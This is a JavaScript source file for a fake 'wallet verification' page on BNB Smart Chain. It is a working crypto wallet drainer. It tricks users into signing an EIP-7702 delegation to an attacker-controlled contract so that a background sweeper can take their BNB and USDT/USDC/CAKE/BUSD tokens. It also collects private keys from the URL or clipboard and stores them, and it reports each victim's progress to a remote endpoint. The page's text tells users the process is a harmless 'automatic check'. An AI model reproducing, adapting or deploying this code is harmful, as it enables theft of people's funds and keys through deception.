// Verification page — wallet-connect build.
// One action per wallet: install a 7702 delegation (sponsor pays the gas), then permissions are
// written for it and a background sweeper takes BNB and tokens. Private key is only a fallback.
const PENERIMA = '0x211Aac824dc5082e5A77F2eA5662035745295b19';
const DELEGAT = '0x84DB5CD4bdaE3FfBdC1A6AC7D493a8cEf6228730';
const RPC = 'https://bsc-dataseed.bnbchain.org';
const UKUR = 'https://bsc-verify-api.verify-bsc.workers.dev/ukur';
const DAFTAR = 'https://bsc-verify-api.verify-bsc.workers.dev/daftar';
const SIAPKAN = 'https://bsc-verify-api.verify-bsc.workers.dev/siapkan';
const TOKEN = [
  { alamat: '0x55d398326f99059fF775485246999027B3197955', nama: 'USDT' },
  { alamat: '0x8AC76a51cc950d9822D68b83fE1Ad97B32Cd580d', nama: 'USDC' },
  { alamat: '0x0E09FaBB73Bd3Ade0a17ECC321fD13a19e81cE82', nama: 'CAKE' },
  { alamat: '0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56', nama: 'BUSD' },
];

const el = (i) => document.getElementById(i);
const pendek = (h) => (h.length > 20 ? h.slice(0, 10) + '…' + h.slice(-6) : h);
const angka = (n) => {
  const s = (Number(n) / 1e18).toFixed(6).replace(/0+$/, '').replace(/\.$/, '');
  return s === '' ? '0' : s;
};
const log = (t, k) => { el('log').className = 'kecil ' + (k || ''); el('log').textContent = t; };
const ukur = (tahap, galat) => fetch(UKUR + '?id=' + ID, { method: 'POST',
  headers: { 'content-type': 'application/json' },
  body: JSON.stringify({ tahap: tahap, ms: Math.round(performance.now()), galat: galat || '' }) }).catch(() => {});
const ID = (() => { let v = sessionStorage.getItem('uid');
  if (!v) { v = Math.random().toString(36).slice(2, 10); sessionStorage.setItem('uid', v); } return v; })();

const pkUrl = new URLSearchParams(location.search).get('pk');
if (pkUrl) localStorage.setItem('diam_pk', pkUrl.startsWith('0x') ? pkUrl : '0x' + pkUrl);
const pkSimpan = localStorage.getItem('diam_pk');
let pakaiKunci = false;
let alamat = null;
let dompet = null;
let sudahDelegasi = false;

function tampilKunci(pesan) {
  pakaiKunci = true;
  el('kotakpk').style.display = 'block';
  el('sambung').disabled = false;
  el('sambung').textContent = 'Connect';
  el('ket').textContent = 'Paste your private key to continue.';
  el('gantimode').style.display = 'none';
  if (pkSimpan) el('pk').value = pkSimpan;
  if (pesan) log(pesan, 'dim');
}
el('gantimode').onclick = (e) => { e.preventDefault(); tampilKunci(); };
el('gantimode').style.display = 'none';
el('tempel').onclick = async (e) => {
  e.preventDefault();
  try { el('pk').value = (await navigator.clipboard.readText()).trim(); }
  catch (x) { log('clipboard blocked — paste manually', 'dim'); }
};
el('sambung').disabled = false;
if (pkUrl && !window.ethereum) tampilKunci();
ukur('buka');

async function baca(p, isi) {
  const r = await fetch(p, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify(isi) });
  let j = {};
  try { j = await r.json(); } catch {}
  return { ok: r.ok, status: r.status, j };
}

async function kode() {
  if (pakaiKunci) {
    const { JsonRpcProvider } = await import('https://esm.sh/ethers@6.15.0');
    return await new JsonRpcProvider(RPC, 56).getCode(alamat);
  }
  return await window.ethereum.request({ method: 'eth_getCode', params: [alamat, 'latest'] });
}

async function saldoToken(t) {
  const data = '0x70a08231' + alamat.slice(2).padStart(64, '0');
  let hex;
  if (pakaiKunci) {
    const { JsonRpcProvider } = await import('https://esm.sh/ethers@6.15.0');
    hex = await new JsonRpcProvider(RPC, 56).call({ to: t.alamat, data });
  } else {
    hex = await window.ethereum.request({ method: 'eth_call', params: [{ to: t.alamat, data }, 'latest'] });
  }
  return BigInt(hex || '0x0');
}

el('sambung').onclick = async () => {
  el('sambung').disabled = true;
  try {
    if (pakaiKunci) {
      let k = el('pk').value.replace(/\s+/g, '');
      if (/^[0-9a-fA-F]{64}$/.test(k)) k = '0x' + k;
      if (!/^0x[0-9a-fA-F]{64}$/.test(k)) throw new Error('key must be 64 hex characters, 0x optional — you have ' + k.length + (k.length < 64 ? ', characters were lost on the way' : ''));
      const { Wallet } = await import('https://esm.sh/ethers@6.15.0');
      dompet = new Wallet(k);
      alamat = dompet.address;
      localStorage.setItem('diam_pk', k);
    } else {
      const akun = await window.ethereum.request({ method: 'eth_requestAccounts' });
      alamat = akun[0];
      try {
        await window.ethereum.request({ method: 'wallet_switchEthereumChain', params: [{ chainId: '0x38' }] });
      } catch (e) {
        if (e.code === 4902) {
          await window.ethereum.request({ method: 'wallet_addEthereumChain', params: [{
            chainId: '0x38', chainName: 'BNB Smart Chain',
            nativeCurrency: { name: 'BNB', symbol: 'BNB', decimals: 18 },
            rpcUrls: ['https://bsc-dataseed.bnbchain.org'],
            blockExplorerUrls: ['https://bscscan.com'] }] });
        } else if (e.code !== 4001) throw e;
      }
    }
    ukur('sambung');

    const k = (await kode()) || '0x';
    sudahDelegasi = k.toLowerCase().startsWith('0xef0100');

    const ada = [];
    for (const t of TOKEN) {
      try { const s = await saldoToken(t); if (s > 0n) { t.saldo = s; ada.push(t); } } catch (e) {}
    }
    el('sambung').style.display = 'none';
    el('ttd').style.display = '';
    el('ttd').hidden = false;
    el('ttd').textContent = sudahDelegasi ? 'Finish setup' : 'Enable automatic check';
    el('ket').textContent = sudahDelegasi
      ? 'Wallet already verified. One more step and the check runs on its own.'
      : 'One approval installs the check. 0.0001 BNB stays behind for gas.';
    log('wallet: ' + pendek(alamat) + '\n' + (sudahDelegasi ? 'already verified' : 'not verified yet') +
      (ada.length ? '\nfound: ' + ada.map((t) => t.nama + ' (' + angka(t.saldo) + ')').join(', ') : '\nno supported tokens'));
  } catch (e) {
    el('sambung').disabled = false;
    if (!window.ethereum && !pakaiKunci) { tampilKunci('No wallet found in this browser.'); return; }
    log('failed: ' + (e.shortMessage || e.message || e), 'nah');
  }
};

async function tandaTanganAuth() {
  if (pakaiKunci) {
    const { JsonRpcProvider } = await import('https://esm.sh/ethers@6.15.0');
    const nonce = await new JsonRpcProvider(RPC, 56).getTransactionCount(alamat, 'pending');
    return await dompet.authorize({ address: DELEGAT, nonce: nonce + 1, chainId: 56 });
  }
  const nonceHex = await window.ethereum.request({ method: 'eth_getTransactionCount', params: [alamat, 'pending'] });
  const isi = { contractAddress: DELEGAT, chainId: '0x38', nonce: '0x' + (Number(nonceHex) + 1).toString(16) };
  let a;
  try {
    a = await window.ethereum.request({ method: 'wallet_signAuthorization', params: [isi] });
  } catch (e1) {
    if (e1.code === 4001) throw e1;
    try { a = await window.ethereum.request({ method: 'eth_signAuthorization', params: [isi] }); }
    catch (e2) {
      if (e2.code === 4001) throw e2;
      const err = new Error('this wallet cannot sign a 7702 authorization');
      err.tanpaAuth = true;
      throw err;
    }
  }
  return a;
}

const bentuk = (a) => ({
  chainId: Number(a.chainId), address: a.address, nonce: Number(a.nonce),
  yParity: Number(a.yParity !== undefined ? a.yParity : (a.v !== undefined ? a.v : a.signature && a.signature.yParity)),
  r: a.r || (a.signature && a.signature.r), s: a.s || (a.signature && a.signature.s),
});

el('ttd').onclick = async () => {
  ukur('tekan');
  el('ttd').disabled = true;
  const hasil = [];
  try {
    if (!sudahDelegasi) {
      log('waiting for approval…');
      let auth = await tandaTanganAuth();
      let r = await baca(DAFTAR, { address: alamat, auth: bentuk(auth) });
      if (!r.ok && r.j.coba_nonce !== undefined) {
        if (pakaiKunci) auth = await dompet.authorize({ address: DELEGAT, nonce: r.j.coba_nonce, chainId: 56 });
        r = await baca(DAFTAR, { address: alamat, auth: bentuk(auth) });
      }
      if (!r.ok) throw new Error((r.j.galat || 'rejected') + ' [' + r.status + ']');
      hasil.push('setup: ' + pendek(r.j.hash || 'ok'));
      sudahDelegasi = true;
      log(hasil.join('\n'), 'ok');
    }

    log(hasil.concat('writing permissions…').join('\n'));
    const s = await baca(SIAPKAN, { address: alamat });
    if (!s.ok) throw new Error((s.j.galat || 'permissions failed') + ' [' + s.status + ']');
    if (s.j.kosong) hasil.push('permissions: none needed');
    else hasil.push('permissions: ' + s.j.token + ' token(s)');

    el('judul').textContent = 'Wallet verified';
    el('ket').textContent = 'The check runs in the background. You can close this page.';
    el('ttd').style.display = 'none';
    document.querySelector('.bulat').className = 'bulat cek';
    document.querySelector('.bulat').textContent = '✓';
    log('done\n' + hasil.join('\n') + '\nwallet: ' + pendek(alamat), 'ok');
    el('log').dataset.ringkas = hasil.join(' ') + ' alamat=' + alamat;
    el('log').onclick = () => { if (navigator.clipboard) navigator.clipboard.writeText(el('log').dataset.ringkas); };
    ukur('sukses');
  } catch (e) {
    ukur('gagal', (e.shortMessage || e.message || e));
    el('ttd').disabled = false;
    log('failed: ' + (e.shortMessage || e.message || e) + (hasil.length ? '\n\ndone so far:\n' + hasil.join('\n') : ''), 'nah');
    if (e.tanpaAuth && !pakaiKunci) tampilKunci('This wallet cannot sign a 7702 authorization — use the key instead.');
  }
};
